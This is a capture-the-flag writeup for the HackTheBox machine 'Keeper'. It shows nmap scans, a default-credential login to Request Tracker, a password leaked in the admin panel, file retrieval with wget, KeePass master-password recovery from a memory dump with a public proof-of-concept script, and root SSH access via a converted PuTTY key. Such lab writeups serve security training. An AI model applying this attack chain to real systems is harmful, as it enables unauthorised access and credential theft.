---
title: "Keeper HackTheBox Writeup: Request Tracker and KeePass Memory Dumps"
description: >-
  Keeper HackTheBox Easy Linux machine writeup covering Abusing Request Tracker,
  Information Leakage, Obtaining KeePass password through memory dump (Privilege
  Escalation), with practical enumeration, e
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - keeper
  - abusing-request-tracker
  - information-leakage
  - penetration-testing
  - privilege-escalation
---

# Keeper

{% embed url="https://app.hackthebox.com/machines/Keeper" %}

{% hint style="warning" %}
**Skills:**

* Abusing Request Tracker
* Information Leakage
* Obtaining KeePass password through memory dump (Privilege Escalation)
{% endhint %}

## Reconaisssance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2858).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**/ Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2859).png" alt="" width="563"><figcaption></figcaption></figure>

**Searching for open ports with Nmap: 22.80**

```bash
nmap -p- --open -n -Pn -vvv --min-rate 5000 10.10.11.227 -oG allPorts 
```

<figure><img src="../../../.gitbook/assets/image (2860).png" alt=""><figcaption></figcaption></figure>

**Scanning the port version with Nmap:** Using Nmap to scan the port version and extracting the information into the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.227 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2861).png" alt=""><figcaption></figcaption></figure>

### Port 80

We discover the domain **keeper.htb** and a subdomain **tickets.keeper.htb**.

<figure><img src="../../../.gitbook/assets/image (2862).png" alt=""><figcaption></figcaption></figure>

We add them to the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (2863).png" alt=""><figcaption></figcaption></figure>

## Request Tracker CMS

Visiting **tickets.keeper.htb** we find an admin panel.

<figure><img src="../../../.gitbook/assets/image (2864).png" alt=""><figcaption></figcaption></figure>

We test the default credentials of **Request Tracker**:

```plaintext
Username: root  
Password: password  
```

<figure><img src="../../../.gitbook/assets/image (2865).png" alt=""><figcaption></figcaption></figure>

Connection successful!

<figure><img src="../../../.gitbook/assets/image (2866).png" alt=""><figcaption></figcaption></figure>

In the **Admin → Users** section we find a user account:

* User: Inorgaard@keeper.htb
* Password: Welcome2023!

<figure><img src="../../../.gitbook/assets/image (2867).png" alt=""><figcaption></figcaption></figure>

#### SSH connection

We use the credentials found to connect via SSH:

```bash
ssh Inorgaard@keeper.htb
```

<figure><img src="../../../.gitbook/assets/image (719).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (720).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### **KeePass database dump**

We find a ZIP file `RT30000.zip` which we download to our machine:

```bash
python3 -m http.server 8080
```

```bash
wget http://10.10.11.227:8080/RT30000.zip
```

<figure><img src="../../../.gitbook/assets/image (721).png" alt=""><figcaption></figcaption></figure>

After extraction, we obtain:

* **KeePassDumpFull.dmp**
* **passcodes.kdbx**

<figure><img src="../../../.gitbook/assets/image (723).png" alt=""><figcaption></figcaption></figure>

We are trying to open `passcodes.kdbx` with KeePassXC:

```bash
keepassxc passcodes.kdbx
```

It asks for a password. We try a bruteforce with **John The Ripper**, without success.

<figure><img src="../../../.gitbook/assets/image (722).png" alt=""><figcaption></figcaption></figure>

### **Keepass - memory dump analysis**

{% embed url="https://github.com/matro7sh/keepass-dump-masterkey" %}

We exploit the `.dmp` file with a Python script:

```bash
python3 poc.py KeePassDumpFull.dmp
```

This reveals unreadable characters. An online search leads us to a likely password:

<figure><img src="../../../.gitbook/assets/image (724).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (725).png" alt="" width="563"><figcaption></figcaption></figure>

**Result**: red porridge with cream

<figure><img src="../../../.gitbook/assets/image (726).png" alt="" width="563"><figcaption></figcaption></figure>

We use this password to unlock KeePass, giving us a **PuTTY encrypted key and root password**.

<figure><img src="../../../.gitbook/assets/image (727).png" alt=""><figcaption></figcaption></figure>

### Convert PuTTY key to OpenSSH format

We need to convert the PuTTY key to OpenSSH format:

```bash
puttygen key.ppk -O private-openssh -o id_rsa
```

Next, make sure your private key has the right permissions:

```bash
chmod 600 id_rsa
```

#### **Connect to SSH server**

```bash
ssh -i id_rsa root@10.10.11.227
```

<figure><img src="../../../.gitbook/assets/image (730).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (731).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (732).png" alt="" width="417"><figcaption></figcaption></figure>
